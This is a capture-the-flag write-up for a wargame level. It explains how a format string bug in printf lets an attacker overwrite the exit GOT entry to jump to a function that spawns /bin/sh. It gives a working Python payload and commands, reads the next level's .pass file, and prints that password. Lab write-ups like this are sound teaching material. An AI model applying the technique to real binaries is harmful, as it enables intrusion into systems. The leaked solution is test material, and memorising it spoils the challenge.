# Exploiting level5 via Format String Vulnerability

---

```text
README: Exploiting level5 via Format String Vulnerability
This guide outlines the process used to exploit a format string vulnerability in the level5 binary to redirect execution and obtain a shell.

1. Vulnerability Analysis
The binary contains a format string vulnerability in the p() function, where printf is called with user-controlled input without a format specifier.


Vulnerable Code: printf(a0); inside p(char *a0).


Target: The function o() which executes system("/bin/sh").


Mechanism: Overwrite the Global Offset Table (GOT) entry of exit with the address of o().

2. Required Information
To build the exploit, the following addresses and offsets were gathered from the system:


Function o Address: 0x080484a4.


exit GOT Address: 0x08049838.


Stack Offset: 4 (Found by inputting AAAA %p... and locating 0x41414141).

3. Exploit Logic
We use the %n specifier to write the address of o into the exit GOT entry. When n() finishes, it calls exit(), which now points to o(), launching a shell.

Calculations:

Target Value (Decimal): 0x080484a4 = 134513828.

Padded Length: 134513828 - 4 (bytes for the GOT address) = 134513824.

4. Execution
Run the following to overwrite the `exit` GOT entry with the address of `o` and then trigger `exit()` while keeping the shell interactive:

```bash
python -c 'import struct; print(struct.pack("<I", 0x08049838) + "%134513824d" + "%4$n")' > /tmp/payload
(cat /tmp/payload; echo; cat) | ./level5
```
5. Post-Exploitation
Once the shell is active:

Identity: Verify with whoami or id.

Retrieve Flag: Access the password for the next level:

Bash
cat /home/user/level6/.pass
Note: If the terminal appears to flood with spaces, that is just the huge `%134513824d` printing spaces via `printf`. Wait a few seconds until it finishes before typing commands.


pass: d3b7bf1025225bd715fa8ccb54ef06ca70b9125ac855aeab4878217177f41a31
```
